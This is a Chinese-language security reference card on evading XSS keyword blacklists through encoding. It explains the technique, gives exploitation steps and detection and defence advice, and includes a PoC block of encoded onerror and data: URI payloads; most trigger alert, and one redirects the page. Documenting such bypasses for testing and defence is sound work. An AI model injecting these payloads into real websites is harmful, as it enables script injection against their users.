---
id: web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64
title: XSS 编码绕过：HTML 十进制实体、JS \\u / \\x / 八进制字符串、String.fromCharCode、unescape(URL 编码)、atob(base64) 与 data:text/html URI
type: scenario
domain: web
path: web/generic/xss
technique: xss-encoding-bypass-entity-unicode-hex-octal-base64
tags:
- xss
- filter-bypass
- encoding
- html-entity
- unicode
- url-encoding
- base64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T13:02:50+08:00'
  notes: 已对照原文『编码绕过』逐项核对：HTML 十进制实体、JS \u 与 \x 转义、八进制 \170\163\163、String.fromCharCode、eval(unescape(%61..))、eval(atob(...))、data:text/html URL 编码与 base64 iframe 载荷均与原文一致（atob 解码结果 document.location='http://www.baidu.com' 已复算）。dedup 复核：top related web-generic-xss-filter-bypass-encoding-obfuscation 仅以其为一条变体提及、核心为双写/大小写/空白，本卡为编码类全集，保留；无 URL/来源。
url: /docs/web/generic/xss/web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64/
draft: false
kb_aliases:
- XSS 编码绕过
- XSS Unicode 编码绕过
- XSS URL 编码绕过
- XSS ASCII 绕过
- XSS hex 八进制绕过
- XSS base64 绕过
- data:text/html iframe XSS
---

## 一句话结论

当 XSS 过滤器按字面黑名单拦截 `alert`、`script`、`javascript:` 等关键字时，可把关键字换成各种编码表示，由浏览器/JS 引擎在运行时还原：HTML 十进制实体 `&#97;&#108;&#101;&#114;&#116;...`、JS Unicode 转义 `\u0061\u006c\u0065\u0072\u0074\u0028\u0022\u0078\u0073\u0073\u0022\u0029\u003b`、hex 转义 `\x61...`、八进制 `\170\163\163`、`String.fromCharCode(...)`、`eval(unescape('%61...'))`、`eval(atob('...'))`，以及 `data:text/html,<URL 编码>` / `data:text/html;base64,...` 的 iframe 载体。

## 原理

- **HTML 实体**：HTML 解析器在解析属性值时先解码 `&#NN;` 数字实体，因此 `onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#34;&#120;&#115;&#115;&#34;&#41;&#59;"` 在浏览器看来就是 `alert("xss");`，而黑名单看不到 `alert` 字面量。
- **JS 转义序列**：JS 字符串/标识符支持 `\uXXXX`、`\xHH` 与八进制 `\NNN` 转义，运行期还原出原字符：`\u0061\u006c\u0065\u0072\u0074` = `alert`；`\x61\x6c\x65\x72\x74` = `alert`；`alert('\170\163\163')` 弹出 `xss`。
- **String.fromCharCode**：用 ASCII 码数组构造字符串再 `eval`：`eval(String.fromCharCode(97,108,101,114,116,40,34,120,115,115,34,41,59))` = `eval('alert("xss");')`。
- **URL 编码 + unescape**：`eval(unescape('%61%6c%65%72%74%28%22%78%73%73%22%29%3b'))`，运行时 unescape 还原整段 `alert("xss");`；URL 内还可编码 `http://` 躲避协议关键字过滤。
- **base64 + atob**：`eval(atob('ZG9jdW1lbnQubG9jYXRpb249J2h0dHA6Ly93d3cuYmFpZHUuY29tJw=='))` 解码出 `document.location='http://www.baidu.com'`。
- **data: URI**：`<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E...">`（URL 编码）或 `data:text/html;base64,...` 把整个 HTML 文档塞进 iframe 的 data URL，经浏览器解码后执行。
- 共同点：过滤在字符串层，浏览器按 HTML/JS/URL 解码规则求值，两层对同一输入理解不一致。

## 触发条件

- 输入进入 HTML 属性/JS 上下文，未被上下文输出编码；
- 过滤是关键字黑名单/正则字面匹配；
- 浏览器允许内联事件处理器（CSP 未禁 `unsafe-inline`）；data: URI 载体需浏览器/策略允许 iframe data URI。

## 利用步骤

1. 先定位过滤：提交 `alert`、`script`、`javascript:` 看哪些被拦。
2. 按被拦层选编码：
   - HTML 层拦关键字 → HTML 十进制实体 `&#97;&#108;...`；
   - JS 上下文 → `\uXXXX`、`\xHH`、八进制 `\NNN`，或 `String.fromCharCode(...)`；
   - 拦 URL 关键字 → `unescape('%61...')` / `escape` 后的 URL 编码；
   - 拦 `alert`/`eval` 字面量 → `eval(atob('...'))`；
   - 整段 HTML 被拦 → `<iframe src="data:text/html,%3C...">` 或 `data:text/html;base64,...`。
3. 在事件属性/伪协议中触发并验证。

## PoC

```html
<!-- HTML 十进制实体 -->
<img src="x" onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#34;&#120;&#115;&#115;&#34;&#41;&#59;">

<!-- JS Unicode 转义 -->
<img src="x" onerror="eval('\u0061\u006c\u0065\u0072\u0074\u0028\u0022\u0078\u0073\u0073\u0022\u0029\u003b')">

<!-- URL 编码 + unescape -->
<img src="x" onerror="eval(unescape('%61%6c%65%72%74%28%22%78%73%73%22%29%3b'))">
<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%31%29%3C%2F%73%63%72%69%70%74%3E"></iframe>

<!-- String.fromCharCode -->
<img src="x" onerror="eval(String.fromCharCode(97,108,101,114,116,40,34,120,115,115,34,41,59))">

<!-- hex 转义 -->
<img src=x onerror=eval('\x61\x6c\x65\x72\x74\x28\x27\x78\x73\x73\x27\x29')>

<!-- 八进制 -->
<img src=x onerror=alert('\170\163\163')>

<!-- base64 + atob -->
<img src="x" onerror="eval(atob('ZG9jdW1lbnQubG9jYXRpb249J2h0dHA6Ly93d3cuYmFpZHUuY29tJw=='))">
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgneHNzJyk8L3NjcmlwdD4=">
```

## 变体与关联

- 字符替换/空白/双写/大小写/实体编码：`web-generic-xss-filter-bypass-encoding-obfuscation`。
- 解码顺序（HTML→URL→JS→SVG）：`web-generic-xss-decode-order-html-url-js-svg-entity`。
- JS Unicode 转义作用域边界：`web-generic-xss-js-unicode-escape-scope-identifier-string-only`。
- 字符黑名单下用 constructor/Function、八进制/hex 与双写重建：`web-generic-xss-char-filter-constructor-function-escape-double-write-native-string`。
- unescape 解码外链 script src：`web-generic-xss-unescape-urlencoded-external-script-src-bypass`。
- data: URI JS 语法 polyglot：`web-generic-xss-eval-url-data-uri-js-syntax-polyglot`。
- 极端黑名单下的 tagged template 调 atob：`web-generic-xss-tagged-template-blacklist-bypass`。

## 检测与防御

- 检测：响应/存储出现 `&#`、`\u00`、`\x`、八进制 `\1xx`、`fromCharCode`、`unescape`、`atob`、`data:text/html` 等模式。
- 防御：上下文相关的输出编码，不用关键字黑名单；富文本白名单 sanitizer；CSP 禁 `unsafe-inline` 并限制 `frame-src`/`script-src`（`data:` 需显式禁止）；对输入先规范化/解码再校验。
